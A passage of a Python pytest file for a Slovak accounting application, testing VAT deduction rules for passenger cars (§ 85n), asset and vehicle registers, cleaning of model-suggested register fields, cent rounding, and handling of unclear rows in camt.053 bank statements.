    x = C.post(D + "/propose").json()
    assert _rows_of(x) == want
    assert not (miss := _in_english(_said(x))), miss
    # ---- karta majetku z návrhu, schválenie, priznanie, kontrolný výkaz a odpisy z ceny 31 220
    a = C.post(V + "/assets", json={**{k: s["asset"][k] for k in ("name", "cost", "date_in", "account")}, "acc_months": 48, "tax_group": 1}).json()["asset"]
    C.post(V + "/links", json={"obj": "asset", "obj_id": a["id"], "doc_id": d["id"]})
    assert C.get(D).json()["car"]["hints"] == []
    r = C.post(D + "/post", json={}).json()
    assert r["status"] == "posted", r
    v = C.get(V + "/vat/2026-12").json()
    assert v["dph"]["rows"]["r21"] == 3220 and v["dph"]["rows"]["r17"] == 0 and v["dph"]["rows"]["r33"] == 3220 and v["dph"]["rows"]["r32"] == 0, v["dph"]["rows"]
    b2 = v["kv"]["sections"]["B2"]
    assert len(b2) == 1 and (b2[0]["z"], b2[0]["d"], b2[0]["o"]) == (28000, 6440, 3220)
    assert 'Z="28000" D="6440" S="23" O="3220"' in C.get(V + "/vat/2026-12/kv.xml").text
    tb = {q["account"]: q for q in C.get(V + "/reports/trial-balance").json()["rows"]}
    assert a["cost"] == 31220 and any(k.startswith("042") and round(q["md"] - q["d"], 2) == 31220 for k, q in tb.items()), tb
    card = next(q for q in C.get(V + "/assets").json()["rows"] if q["id"] == a["id"])
    assert card["cost"] == 31220


def test_passenger_car_recalculation_after_the_vehicle_is_created():
    """Vozidlo založené z dokladu s iným režimom: riadky sa samy nezmenia, doklad ponúkne prepočet; pôvodné riadky sa dajú vrátiť. Celá suma s N0
    zo staršieho návrhu sa vie rozložiť späť podľa dokladu. Upozornenie pri plnom odpočte a pri N0 zastaví aj schválenie."""
    from app import db, ledger
    _, V = _firm("Auto prepočet s. r. o.")
    half = [("042", "321", 28000, "N23", "Z"), ("042", "321", 3220, "N23", "N"), ("343", "321", 3220, "N23", "D")]
    did = _inbox_doc(V, [("Škoda Octavia Combi", 28000, 23)], _CAR); D = V + f"/documents/{did}"
    x = C.post(D + "/propose").json(); assert _rows_of(x) == half and x["car"]["recalc"] is None
    v = C.post(V + "/vehicles", json={"plate": "BA111CC", "name": "Octavia", "dmv_cat": "M1", "vat_pct": 100, "tax_pct": 100}).json()
    a = C.post(V + "/assets", json={"name": "Octavia", "cost": 31220, "date_in": "2026-12-18", "account": "022", "acc_months": 48, "tax_group": 1}).json()["asset"]["id"]
    for o, i in (("vehicle", v["id"]), ("asset", a)):
        C.post(V + "/links", json={"obj": o, "obj_id": i, "doc_id": did})
    x = C.get(D).json(); q = x["car"]["recalc"]
    assert _rows_of(x) == half and (q["plate"], q["vat_pct"], q["now"], q["new"], q["same"]) == ("BA111CC", 100, 3220, 6440, False)
    y = C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}).json()
    assert _rows_of(y) == [("042", "321", 28000, "N23", "Z"), ("343", "321", 6440, "N23", "D")] and y["car"]["recalc"] is None and y["car"]["warn"] is None
    assert {e["vehicle"] for e in y["entries"]} == {"BA111CC"} and "31 220,00" in y["car"]["hints"][0] and "28 000,00" in y["car"]["hints"][0]       # karta má starú cenu
    z = C.put(D + "/entries", json={"entries": x["entries"]}).json(); assert _rows_of(z) == half and z["car"]["recalc"]["new"] == 6440
    C.patch(V + f"/vehicles/{v['id']}", json={"vat_pct": 0})
    y = C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}).json()
    assert _rows_of(y) == [("042", "321", 28000, "N23", "Z"), ("042", "321", 6440, "N23", "N")] and y["car"] ["warn"] is None
    C.patch(V + f"/vehicles/{v['id']}", json={"vat_pct": 50})
    y = C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}).json(); assert _rows_of(y) == half
    # účet zmenený len na riadku základu: program na to upozorní
    C.patch(V + f"/entries/{y['entries'][0]['id']}", json={"md": "022"}); q = C.get(D).json()["car"]; assert "účte 042, jej základ na účte 022" in q["hints"][0] and q["recalc"] is None and not _in_english(q["hints"])
    C.patch(V + f"/entries/{y['entries'][0]['id']}", json={"md": "042"})
    # ten istý režim: riadky sa len priradia k vozidlu
    d2 = _inbox_doc(V, [("Renault Clio", 20000, 23)], [{"obj": "vehicle", "fields": {"name": "Renault Clio", "dmv_cat": "M1"}}]); C.post(V + f"/documents/{d2}/propose")
    w = C.post(V + "/vehicles", json={"plate": "BA222CC", "name": "Clio"}).json(); C.post(V + "/links", json={"obj": "vehicle", "obj_id": w["id"], "doc_id": d2})
    q = C.get(V + f"/documents/{d2}").json()["car"]["recalc"]; assert q["same"] and q["now"] == q["new"] == 2300
    # starší návrh: 34 440 s N0 - upozornenie, otázka pri schválení, hromadné schválenie doklad preskočí, prepočet ho rozloží
    C.put(D + "/entries", json={"entries": [{"date": "2026-12-18", "md": "042", "d": "321", "amount": 34440, "vat_code": "N0", "vat_part": "Z", "text": "Auto", "partner_id": x["partner_id"], "ref": x["vs"]}]})
    y = C.get(D).json(); assert "bez odpočtu DPH" in y["car"]["warn"]
    assert "bez odpočtu DPH" in C.post(D + "/post", json={}).json()["needs_confirm"] and C.get(D).json()["status"] == "proposed"
    s = C.post(V + "/documents-bulk/post", json={"ids": [did]}).json()["skipped"]; assert "§ 85n" in s[0]["reason"]
    y = C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}).json(); assert _rows_of(y) == half and y["car"]["warn"] is None
    # plný odpočet pri aute s režimom 50 %
    C.put(D + "/entries", json={"entries": [{"date": "2026-12-18", "md": m, "d": "321", "amount": n, "vat_code": "N23", "vat_part": p, "text": "Auto", "partner_id": x["partner_id"], "ref": x["vs"]} for m, n, p in (("042", 28000, "Z"), ("343", 6440, "D"))]})
    y = C.get(D).json(); assert "plný odpočet DPH" in y["car"]["warn"] and y["car"]["recalc"]["new"] == 3220
    # zaúčtovaný doklad sa neponúka ani neprepočíta; vozidlo inej firmy sa nedá použiť
    C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}); assert C.post(D + "/post", json={}).json()["status"] == "posted"
    assert C.get(D).json()["car"] == {"warn": None, "hints": [], "recalc": None} and C.post(D + "/vehicle-rows", json={"vehicle_id": v["id"]}).status_code == 400
    _, W = _firm("Auto cudzie s. r. o."); other = C.post(W + "/vehicles", json={"plate": "BA333CC"}).json()["id"]
    assert C.post(V + f"/documents/{d2}/vehicle-rows", json={"vehicle_id": other}).status_code == 404
    # karta majetku založená, riadok ostal v náklade
    d3 = _inbox_doc(V, [("Zariadenie dielne", 4800, 23)]); C.put(V + f"/documents/{d3}/entries", json={"entries": [{"date": "2026-12-18", "md": m, "d": "321", "amount": n, "vat_code": "N23", "vat_part": p, "text": "Zariadenie"} for m, n, p in (("518", 4800, "Z"), ("343", 1104, "D"))]})
    a3 = C.post(V + "/assets", json={"name": "Zariadenie", "cost": 4800, "date_in": "2026-12-18", "account": "022", "acc_months": 72, "tax_group": 2}).json()["asset"]["id"]
    C.post(V + "/links", json={"obj": "asset", "obj_id": a3, "doc_id": d3})
    assert "stále v náklade (účet 518)" in C.get(V + f"/documents/{d3}").json()["car"]["hints"][0]


def test_passenger_car_boundaries():
    """Kedy sa § 85n nepoužije alebo sa použije inak: N1, dodanie pred 1. 1. 2026 a po 30. 6. 2028, neplatiteľ, tovar na predaj, samozdanenie, dobropis,
    nájom, služby a tovar k vozidlu z evidencie, viac áut na jednom doklade, pravidlo firmy bez odpočtu."""
    from app import cars, db
    assert [cars.category(x) for x in ("M1", "M1 osobné", "m1g", "L3e-A2", "N1", "iné", None)] == ["M1", "M1", "M1", "L3e", "N1", None, None]
    _, V = _firm("Auto hranice s. r. o.")
    heard = []
    def prop(did):
        x = C.post(V + f"/documents/{did}/propose").json(); heard.extend(_said(x)); return x
    amounts = lambda x: [(r[0], r[2], r[4]) for r in _rows_of(x)]
    full = [("042", 20000, "Z"), ("343", 4600, "D")]
    n1 = [{"obj": "vehicle", "fields": {"name": "Peugeot Partner", "dmv_cat": "N1"}}]
    x = prop(_inbox_doc(V, [("Peugeot Partner", 20000, 23)], n1)); assert amounts(x) == full and "85n" not in x["ai_note"] and x["car"]["warn"] is None
    assert next(q for q in x["suggest"] if q["obj"] == "vehicle")["fields"]["vat_pct"] == 100
    x = prop(_inbox_doc(V, [("Nákladné vozidlo Iveco", 20000, 23)])); assert amounts(x) == full and "85n" not in x["ai_note"]
    x = prop(_inbox_doc(V, [("Škoda Octavia", 20000, 23)], _CAR, date="2025-12-30")); assert amounts(x) == full and "pred 1. 1. 2026" in x["ai_note"] and x["car"]["warn"] is None
    x = prop(_inbox_doc(V, [("Škoda Octavia", 20000, 23)], _CAR, date="2028-06-30")); assert amounts(x)[1] == ("042", 2300, "N")
    x = prop(_inbox_doc(V, [("Škoda Octavia", 20000, 23)], _CAR, date="2028-07-01")); assert amounts(x) == full
    x = prop(_inbox_doc(V, [("Motocykel", 9000, 23)], [{"obj": "vehicle", "fields": {"name": "Motocykel", "dmv_cat": "L3e"}}])); assert amounts(x) == [("042", 9000, "Z"), ("042", 1035, "N"), ("343", 1035, "D")]
    # nepárny cent: 50 % z 2 300,01 je 1 150,01 a zvyšok 1 150,00, spolu presne daň z dokladu
    x = prop(_inbox_doc(V, [("Osobný automobil", 10000.04, 23)], _CAR)); assert sum(r[2] for r in _rows_of(x)[1:]) == 2300.01 and x["total"] == 12300.05
    # auto a doplnky na jednej faktúre, dve sadzby; iný majetok na tom istom doklade ostane s plným odpočtom
    recs = _CAR + [{"obj": "asset", "fields": {"name": "Škoda Octavia Combi", "cost": 28000}}, {"obj": "asset", "fields": {"name": "Kompresor dielenský", "cost": 2000}}]
    x = prop(_inbox_doc(V, [("Škoda Octavia Combi", 28000, 23), ("Zimné pneumatiky", 400, 23), ("Kompresor dielenský", 2000, 23)], recs))
    assert [r for r in amounts(x) if r[2] != "Z"] == [("042", 3220, "N"), ("343", 3220, "D"), (amounts(x)[3][0], 46, "N"), ("343", 46, "D"), ("343", 460, "D")], amounts(x)
    # nepatrí sem: doprava autom, servis neznámeho auta, prenájom plochy
    for t in ("Doprava automobilom Bratislava - Košice", "Servis vozidla Škoda", "Reklama na vozidle", "Mesačný prenájom garáže pre vozidlo", "Diely pre automobilový priemysel", "Autorská odmena"):
        x = prop(_inbox_doc(V, [(t, 3000, 23)], partner="Služby Vzor " + t[:3])); assert not any(r[4] == "N" for r in _rows_of(x)) and "85n" not in x["ai_note"], t
    # tovar na ďalší predaj (131) nie je dlhodobý majetok
    m = C.post(V + "/rules", json={"pattern": "auto na predaj*", "account": "131", "name": "Autá na predaj"}); assert m.status_code == 200, m.text
    x = prop(_inbox_doc(V, [("Auto na predaj Škoda Octavia", 20000, 23)], _CAR, partner="Iný autosalón")); assert amounts(x) == [("131", 20000, "Z"), ("343", 4600, "D")] and x["car"]["warn"] is None
    # pravidlo firmy bez odpočtu platí, ale program naň upozorní
    C.post(V + "/rules", json={"pattern": "auto lekára*", "account": "042", "vat_code": "N0", "name": "Bez nároku"})
    x = prop(_inbox_doc(V, [("Auto lekára Škoda Octavia", 20000, 23)], _CAR, partner="Tretí autosalón")); assert amounts(x) == [("042", 24600, "Z")] and "nemá nárok" in x["ai_note"] and "bez odpočtu" in x["car"]["warn"]
    # nájom: dlhodobý 50 %, bez náznaku dĺžky len upozornenie
    x = prop(_inbox_doc(V, [("Operatívny lízing osobného automobilu 12/2026", 400, 23)], partner="Lízing Vzor")); assert amounts(x) == [("518", 400, "Z"), ("518", 46, "N"), ("343", 46, "D")] and "ods. 2" in x["ai_note"] and not any(e["pp"] for e in x["entries"])
    x = prop(_inbox_doc(V, [("Prenájom automobilu 3 dni", 150, 23)], partner="Požičovňa Vzor")); assert not any(r[4] == "N" for r in _rows_of(x)) and "krátkodobý" in x["ai_note"] and x["car"]["warn"] is None
    # samozdanenie: návrh ostane, rozdelenie je na účtovníkovi
    from app import ledger
    de = _inbox_doc(V, [("Škoda Octavia", 20000, 0)], _CAR, partner="Autohaus Muster GmbH"); db.run("UPDATE partners SET country='DE', ic_dph='DE999999999' WHERE name='Autohaus Muster GmbH'"); db.commit()
    x = prop(de); assert "samozdaní" in x["ai_note"] or "samozdanením" in x["ai_note"]
    y = _inbox_doc(V, [("Operatívny lízing osobného automobilu", 400, 23)], partner="Lízing Vzor 2"); x = C.get(V + f"/documents/{y}").json()
    assert "§ 85n ods. 2" in next(q for q in x["suggest"] if q["obj"] == "schedule")["note"]
    # ---- vozidlo z evidencie podľa EČV na doklade: služby, tovar, nájom (ods. 2 a 3) a nedaňová časť 20 %
    o = C.post(V + "/vehicles", json={"plate": "BA777AA", "name": "Octavia", "dmv_cat": "M1"}).json(); C.post(V + "/vehicles", json={"plate": "BA888AA", "name": "Partner", "dmv_cat": "N1", "vat_pct": 100, "tax_pct": 100})
    x = prop(_inbox_doc(V, [("Servis vozidla BA 777 AA", 200, 23)], partner="Autoservis Vzor"))
    assert amounts(x) == [("511", 200, "Z"), ("511", 23, "N"), ("343", 23, "D")] and [e["pp"] for e in x["entries"]] == [40, 23, 0] and "BA777AA" in x["ai_note"] and x["car"]["recalc"] is None
    x = prop(_inbox_doc(V, [("Nafta BA777AA", 100, 23), ("Nafta BA888AA", 50, 23)], partner="Pumpa Vzor")); assert amounts(x) == [("501", 100, "Z"), ("501", 11.5, "N"), ("343", 11.5, "D"), ("501", 50, "Z"), ("343", 11.5, "D")]
    x = prop(_inbox_doc(V, [("Umytie áut BA777AA, BA888AA", 40, 23)], partner="Umyváreň Vzor")); assert not any(r[4] == "N" for r in _rows_of(x))       # nedá sa rozdeliť medzi dve autá
    x = prop(_inbox_doc(V, [("Servis vozidla BA777AA", 200, 23)], partner="Autoservis Vzor", date="2025-12-20")); assert not any(r[4] == "N" for r in _rows_of(x)) and x["car"]["recalc"] is None
    # návrh modelu pri vozidle z evidencie: značka vozidla sa nestratí
    c1 = int(V.rsplit("/", 1)[1]); C.patch(V, json={"ai_read": 1}); did = _inbox_doc(V, [("Oprava BA777AA", 100, 23)], partner="Servis model")
    x, _ = _with_model({"lines": [{"account": "511", "base": 100, "vat_code": "N23", "rate": 23, "text": "Oprava auta"}], "confidence": 0.9, "note": "Oprava."}, lambda: prop(did)); assert amounts(x) == [("511", 100, "Z"), ("511", 11.5, "N"), ("343", 11.5, "D")]
    # ---- dobropis: v rozsahu pôvodného odpočtu
    a = _inbox_doc(V, [("Škoda Octavia Combi", 28000, 23)], _CAR, partner="Dobropis salón"); prop(a); num = C.get(V + f"/documents/{a}").json()["ext_number"]
    cr = _inbox_doc(V, [("Zľava Škoda Octavia Combi", 1000, 23)], _CAR, partner="Dobropis salón", sign=-1, corrects={"number": num})
    x = prop(cr); assert [(r[0], r[1], r[2], r[4]) for r in _rows_of(x)] == [("321", "042", 1000, "Z"), ("321", "042", 115, "N"), ("321", "343", 115, "D")] and "rovnako ako pri pôvodnej faktúre" in x["ai_note"], (_rows_of(x), x["ai_note"])
    b = _inbox_doc(V, [("Škoda Fabia", 15000, 23)], [{"obj": "vehicle", "fields": {"name": "Škoda Fabia", "dmv_cat": "M1"}}], partner="Dobropis salón", date="2025-11-10"); prop(b); num = C.get(V + f"/documents/{b}").json()["ext_number"]
    x = prop(_inbox_doc(V, [("Zľava Škoda Fabia", 1000, 23)], [{"obj": "vehicle", "fields": {"name": "Škoda Fabia", "dmv_cat": "M1"}}], partner="Dobropis salón", sign=-1, corrects={"number": num}))
    assert not any(r[4] == "N" for r in _rows_of(x)) and "plný odpočet, oprava je v tom istom rozsahu" in x["ai_note"] and x["car"]["warn"] is None
    x = prop(_inbox_doc(V, [("Zľava Škoda Octavia Combi", 2000, 23)], _CAR, partner="Neznámy salón", sign=-1)); assert any(r[4] == "N" for r in _rows_of(x)) and "§ 53" in x["ai_note"]
    assert not (miss := _in_english(heard)), miss
    # ---- neplatiteľ DPH: celá suma do ceny auta, žiadny kód; pri službách len nedaňová časť
    _, W = _firm("Auto neplatiteľ s. r. o.", vat_payer=0, ic_dph=None)
    x = C.post(W + f"/documents/{_inbox_doc(W, [('Škoda Octavia Combi', 28000, 23)], _CAR)}/propose").json()
    assert _rows_of(x) == [("042", "321", 34440, None, None)] and "85n" not in x["ai_note"] and x["car"]["warn"] is None
    C.post(W + "/vehicles", json={"plate": "KE111AA", "vat_pct": 0})
    x = C.post(W + f"/documents/{_inbox_doc(W, [('Servis KE111AA', 100, 23)], partner='Servis W')}/propose").json(); assert [(e["md"], e["amount"], e["pp"]) for e in x["entries"]] == [("511", 123, 24.6)]


def test_register_fields_with_descriptions_and_the_trace_of_rejected_ones(tmp_path):
    """Model prepísal možnosť aj s popisom („op_lease nájom a operatívny lízing“): pole sa číta podľa kódu, popis bez kódu podľa slov. Čo sa použiť nedá, má
    pri doklade vetu s dôvodom. Názvy sa skracujú na konci slova. Strany zmluvy sú text pre človeka, cudzia zmluva sa do evidencie nenavrhuje."""
    from app import reader, suggest
    real = {"obj": "schedule", "why": "zmluva", "fields": {"kind": "op_lease nájom a operatívny lízing", "name": "Multifunkčné kopírovacie zariadenie MK-300, výrobné číslo 0883", "partner": "SKÚŠKA Prenájom techniky, s. r. o.",
                                                          "contract_no": "OL-883/2026", "vs": "8832026", "start_date": "2027-01-01", "first_due": "2027-01-15", "amount": 120.0, "n": 36, "vat_rate": 23}}
    off = []
    assert suggest.clean([real], off) == [{"obj": "schedule", "why": "zmluva", "fields": {"kind": "op_lease", "name": real["fields"]["name"], "partner": real["fields"]["partner"], "contract_no": "OL-883/2026", "vs": "8832026",
                                                                                           "start_date": "2027-01-01", "first_due": "2027-01-15", "principal": 120.0, "n": 36, "vat_rate": 23.0}}] and off == []
    kind = lambda v: (suggest.clean([{"obj": "schedule", "fields": {"kind": v, "amount": 1}}]) or [{"fields": {}}])[0]["fields"].get("kind")
    assert [kind(v) for v in ("loan", "loan úver", "LOAN", "Úver", "finančný lízing", "nájom a operatívny lízing", "časové rozlíšenie", "accrual: časové rozlíšenie", "loan|fin_lease", "lízing", "x")] == \
        ["loan", "loan", "loan", "loan", "fin_lease", "op_lease", "accrual", "accrual", None, None, None]
    one = lambda o, **f: suggest.clean([{"obj": o, "fields": {"name": "X", "cost": 5000, **f}}])[0]["fields"]
    assert [one("asset", account=v).get("account") for v in ("022", "022 hnuteľné veci", "stavby", "118")] == ["022", "022", "021", None]
    assert [one("vehicle", fuel=v).get("dmv_fuel") for v in ("std", "el len elektrina", "nafta", "hybrid (benzín + elektrina)", "elektrina", "CNG", "std|el|hyb")] == ["std", "el", "std", None, "el", "gas", None]
    assert one("asset", cost="28 000,00 EUR")["cost"] == 28000 and one("asset", cost="28,000.00")["cost"] == 28000 and one("asset", tax_group="1 (4 roky)")["tax_group"] == 1 and one("asset", date_in="18. 12. 2026")["date_in"] == "2026-12-18"
    long = one("asset", name="Zmluva o nájme zariadenia uzatvorená medzi prenajímateľom SKÚŠKA Prenájom techniky a nájomcom DEMO Ateliér, spoločnosť s ručením obmedzeným")["name"]
    assert len(long) <= 120 and long.endswith(" …") and long[:-2].split()[-1] in ("DEMO", "Ateliér,", "nájomcom", "spoločnosť")
    # stopa po zahodenom návrhu a po jednotlivom poli
    off = []
    got = suggest.clean([{"obj": "schedule", "fields": {"kind": "lízing", "amount": 100, "n": 12}}, {"obj": "vehicle", "fields": {"name": "Auto", "category": "osobné", "fuel": "std|el"}}, {"obj": "účet"}], off)
    assert [g["obj"] for g in got] == ["vehicle"]
    said = suggest.trace({"read": {"records_off": off}})
    assert said[0] == "Zmluva: druh - model uviedol „lízing“, návrh do evidencie sa preto nedal pripraviť" and any("kategória - model uviedol „osobné“" in x for x in said) and any("pohon" in x for x in said) and len(said) == 4, said
    assert not (miss := _in_english(said)), miss
    # ---- celá cesta: záznam odpovede -> doklad
    smp = _samples(); c, V = _firm("Zmluvy test s. r. o.", ai_read=1); C.patch(V, json={"ai_read": 1})
    files = smp.registers(tmp_path, {"name": c["name"], "addr": "Skúšobná 6, 811 01 Bratislava", "ico": c["ico"], "dic": c["dic"], "ic_dph": c["ic_dph"]})
    def read(name, model=1):
        d = C.post(V + f"/inbox?filename={name}", content=files[name]).json()
        r = C.post(V + f"/documents/{d['id']}/read?wait=1&model={model}"); assert r.status_code == 200, r.text
        return C.get(V + f"/documents/{d['id']}").json()
    try:
        C.put("/api/v1/ai", json={"engine": "replay", "replay": str(tmp_path / "zaznamy")})
        x = read("zmluva_najom_kopirka.pdf"); s = x["suggest"][0]
        assert s["source"] == "ai" and (s["fields"]["kind"], s["fields"]["n"], s["fields"]["principal"], s["fields"]["first_due"], s["fields"]["contract_no"]) == ("op_lease", 36, 120, "2027-01-15", "OL-883/2026")
        assert "SKÚŠKA Prenájom techniky, s. r. o. (prenajímateľ, IČO 99000883) / Zmluvy test s. r. o. (nájomca, IČO " in x["ai_note"] and "{" not in x["ai_note"], x["ai_note"]
        y = read("zmluva_najom_cudzia.pdf")
        assert y["suggest"] == [] and y["meta"]["read"]["foreign"] is True and "Firma v nej nie je zmluvnou stranou" in y["ai_note"] and "Budovy Vzor, a. s." in y["ai_note"] and y["status"] == "inbox"
    finally:
        C.put("/api/v1/ai", json={"engine": "off", "replay": ""})
    C.delete(V + f"/documents/{y['id']}"); C.delete(V + f"/documents/{x['id']}")
    y = read("zmluva_najom_cudzia.pdf", 0); assert y["suggest"] == [] and y["meta"]["read"]["foreign"]                  # to isté bez modelu, z textu PDF
    x = read("zmluva_najom_kopirka.pdf", 0); assert [q["obj"] for q in x["suggest"]] == ["schedule"] and not x["meta"]["read"].get("foreign")
    f = lambda parties, text="": reader.foreign_contract(c, {"type": "contract", "parties": [reader.party_of(p) for p in parties]}, text)
    assert f(["A, s. r. o.", "B, a. s. (IČO 99000094)"]) and not f(["A, s. r. o."]) and not f([]) and not f([{"name": "Zmluvy test"}, {"name": "B"}]) and not f(["A", {"ico": c["ico"]}])


def test_own_row_from_the_offered_sum_keeps_the_cent_and_credit_note_says_the_side():
    """Riadok zapísaný z ponúknutej sumy s daňou: 30,13 = 24,50 + 5,63, nie 24,50 + 5,64. Upozornenie pri dobropise hovorí, na ktorej strane je 321."""
    from app import intake, reader
    c, V = _firm("Cent test s. r. o.")
    d = C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ centu", "ext_number": "C1", "date_issue": "2026-12-05", "total": 226.93, "lines": [{"account": "518", "base": 160, "vat_code": "N23"}]}).json()
    body = {"doc_id": d["id"], "date": "2026-12-05", "md": "518", "d": "321", "amount": 24.5, "vat_code": "N23", "text": "zvyšok", "partner_id": d["partner_id"], "ref": d["vs"], "with_vat": True}
    r = C.post(V + "/entries", json={**body, "vat_amount": 5.63}); assert r.status_code == 200, r.text
    x = C.get(V + f"/documents/{d['id']}").json()
    assert [e["amount"] for e in x["entries"]] == [160, 36.8, 24.5, 5.63] and round(sum(e["amount"] for e in x["entries"]), 2) == 226.93
    assert C.post(V + "/entries", json={**body, "vat_amount": 7}).status_code == 400 and len(C.get(V + f"/documents/{d['id']}").json()["entries"]) == 4
    C.post(V + "/entries", json=body); assert C.get(V + f"/documents/{d['id']}").json()["entries"][-1]["amount"] == 5.64          # základ napísaný ručne: daň zo základu ako doteraz
    from app import db, ledger
    did = ledger.create_document(c["id"], {"kind": "FP", "status": "inbox", "source": "upload", "text": "dobropis.pdf"}); db.commit()
    doc = db.one("SELECT * FROM documents WHERE id=?", (did,))
    raw = reader.clean({"type": "credit_note", "number": "D7", "ref_number": "C1", "date_issue": "2026-12-10", "total": 10.23, "total_net": 8.32, "vat_total": 1.91, "supplier": {"name": "Dodávateľ centu"},
                        "customer": {"ico": c["ico"]}, "lines": [{"name": "Vrátený tovar", "base": 8.32, "rate": 23, "vat": 1.91}], "confidence": 0.9})
    raw["triage"] = reader.triage(c, raw); intake._book(db.one("SELECT * FROM companies WHERE id=?", (c["id"],)), doc, raw, "test", "ai"); db.commit()
    x = C.get(V + f"/documents/{did}").json()
    assert [(e["md"], e["d"], e["amount"]) for e in x["entries"]] == [("321", x["entries"][0]["d"], 8.32), ("321", "343", 1.91)]
    assert "321 na strane MD a sumy riadkov sú kladné" in x["ai_note"] and "sumy sú záporné" not in x["ai_note"]
    C.patch(V + f"/entries/{x['entries'][0]['id']}", json={"md": "501", "d": "518", "force": True})
    assert "-10,23" in C.post(V + f"/documents/{did}/post", json={}).json()["needs_confirm"]


# ------------------------------------------------------------------ nevyjasnené riadky výpisov, kódy banky a skupiny, tabuľka poskytovateľov
OWN_IBAN = "SK2111000000002900009999"


def _camt(rows, seq=1, iban=OWN_IBAN, ccy="EUR"):
    """rows: (deň, suma so znamienkom, názov, text[, {vs, iban, code}]); kód banky je v BkTxCd/Prtry/Cd ako v slovenských výpisoch."""
    out = []
    for r in rows:
        day, amt, name, text, o = *r[:4], (r[4] if len(r) > 4 else {})
        side = "Dbtr" if amt > 0 else "Cdtr"
        out.append(f'<Ntry><Amt Ccy="{ccy}">{abs(amt):.2f}</Amt><CdtDbtInd>{"CRDT" if amt > 0 else "DBIT"}</CdtDbtInd><BookgDt><Dt>{day}</Dt></BookgDt>'
                   + (f'<BkTxCd><Prtry><Cd>{o["code"]}</Cd><Issr>SBA</Issr></Prtry></BkTxCd>' if o.get("code") else "") + "<NtryDtls><TxDtls>"
                   + (f'<Refs><EndToEndId>/VS{o["vs"]}</EndToEndId></Refs>' if o.get("vs") else "")
                   + (f'<RltdPties><{side}><Nm>{name}</Nm></{side}>' + (f'<{side}Acct><Id><IBAN>{o["iban"]}</IBAN></Id></{side}Acct>' if o.get("iban") else "") + "</RltdPties>" if name or o.get("iban") else "")
                   + (f"<RmtInf><Ustrd>{text}</Ustrd></RmtInf>" if text else "") + "</TxDtls></NtryDtls></Ntry>")
    return (f'<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt><Id>S{seq}</Id><ElctrncSeqNb>{seq}</ElctrncSeqNb>'
            f'<Acct><Id><IBAN>{iban}</IBAN></Id></Acct>{"".join(out)}</Stmt></BkToCstmrStmt></Document>').encode()


def _bank_firm(name, **kw):
    cid = C.post("/api/v1/companies", json={"name": name, "vat_payer": 0, "year": 2026, "iban": OWN_IBAN, **kw}).json()["id"]
    return cid, f"/api/v1/c/{cid}"


def _load(V, rows, seq=1, **kw):
    r = C.post(V + f"/inbox?filename=vypis{seq}.xml", content=_camt(rows, seq, **kw))
    assert r.status_code == 200, r.text
    return C.get(V + f"/documents/{r.json()['doc_id']}").json()


def _post(V, did):
    r = C.post(V + f"/documents/{did}/post", json={"force": True})
    assert r.status_code == 200 and r.json()["status"] == "posted", r.text
    return r.json()


def _bill(V, kind, partner, ext, amount, day="2026-12-01", **kw):
    r = C.post(V + "/documents", json={"kind": kind, "partner": partner, "ext_number": ext, "date_issue": day, "lines": [{"account": "518" if kind == "FP" else "602", "base": amount}], "post": True, **kw}).json()
    assert r.get("status") == "posted", r
    return r


def test_unclear_statement_rows_keep_the_balance_sheet_and_are_counted():
    """Hotovo keď 1: neznáma platba von aj dnu je na 378.999 a 379.999, súvaha sedí, oba riadky majú značku a vlastný symbol a sú v Moje firmy aj po zaúčtovaní."""
    cid, V = _bank_firm("Nevyjasnená jedna s. r. o.")
    d = _load(V, [("2026-12-10", -100, "Neznámy obchod", "nákup", {"vs": "777"}), ("2026-12-11", 250, "Niekto", "platba"), ("2026-12-12", -100, "Neznámy obchod", "nákup")])
    rows = d["entries"]
    assert [(e["md"], e["d"]) for e in rows] == [("378.999", "221"), ("221", "379.999"), ("378.999", "221")]
    assert [e["ref"] for e in rows] == [f"{d['number']}/{n}" for n in (1, 2, 3)] and rows[0]["bank_vs"] == "777" and all(e["unclear"] for e in rows)
    names = {a["number"]: a["name"] for a in C.get(V + "/accounts").json()} if isinstance(C.get(V + "/accounts").json(), list) else {}
    assert not names or names["378.999"].startswith("Nevyjasnené výdavky")
    firm = lambda: next(x for x in C.get("/api/v1/overview").json() if x["id"] == cid)
    assert (firm()["bank_rows"], firm()["bank_sum"]) == (3, 450)
    ask = C.post(V + f"/documents/{d['id']}/post").json()["needs_confirm"]
    assert "2 v sume 200,00 na 378.999" in ask and "1 v sume 250,00 na 379.999" in ask
    _post(V, d["id"])
    assert (firm()["bank_rows"], firm()["bank_sum"]) == (3, 450)
    st = C.get(V + "/reports/statements?date_to=2026-12-31").json()
    assert abs(st["diff"]) < 0.005 and not st["unknown_accounts"], (st["diff"], st["unknown_accounts"])
    it = [i for i in C.get(V + "/reports/open-items").json() if i.get("unclear")]
    assert [(i["ref"], i["balance"], i["partner"].startswith("Ne") or i["partner"].startswith("Ni")) for i in it] == [(f"{d['number']}/1", 100, True), (f"{d['number']}/3", 100, True), (f"{d['number']}/2", -250, True)]
    assert len(C.get(V + "/journal?status=unclear").json()) == 3
    ck = {c["code"]: c for c in C.get(V + "/checks/2026-12").json()["checks"]}
    assert ck["unclear"]["level"] == "warn" and ck["unclear"]["count"] == 3 and ck["open_items"]["level"] == "ok"
    ye = {c["code"]: c for c in C.get(V + "/year-close/checks").json()["checks"]}
    assert ye["acct_378.999"]["level"] == ye["acct_379.999"]["level"] == "err" and C.post(V + "/year-close", json={"confirm": True}).status_code == 400
    # 379.999 nie je v príkaze SEPA, v pásmach splatnosti, v exporte saldokonta pre klienta ani na jeho obrazovkách
    x = next(i for i in it if i["account"] == "379.999")
    assert "250.00" not in C.post(V + "/export/sepa.xml", json={"items": [{"account": "379.999", "partner_id": None, "ref": x["ref"]}]}).text
    assert not C.get(V + "/reports/ageing?side=P&date_to=2026-12-31").json()["rows"] and not C.get(V + "/reports/ageing?side=R&date_to=2026-12-31").json()["rows"]
    pay = C.get(V + "/client/payments").json()
    assert not pay["payables"] and not pay["receivables"]
    import io
    from openpyxl import load_workbook
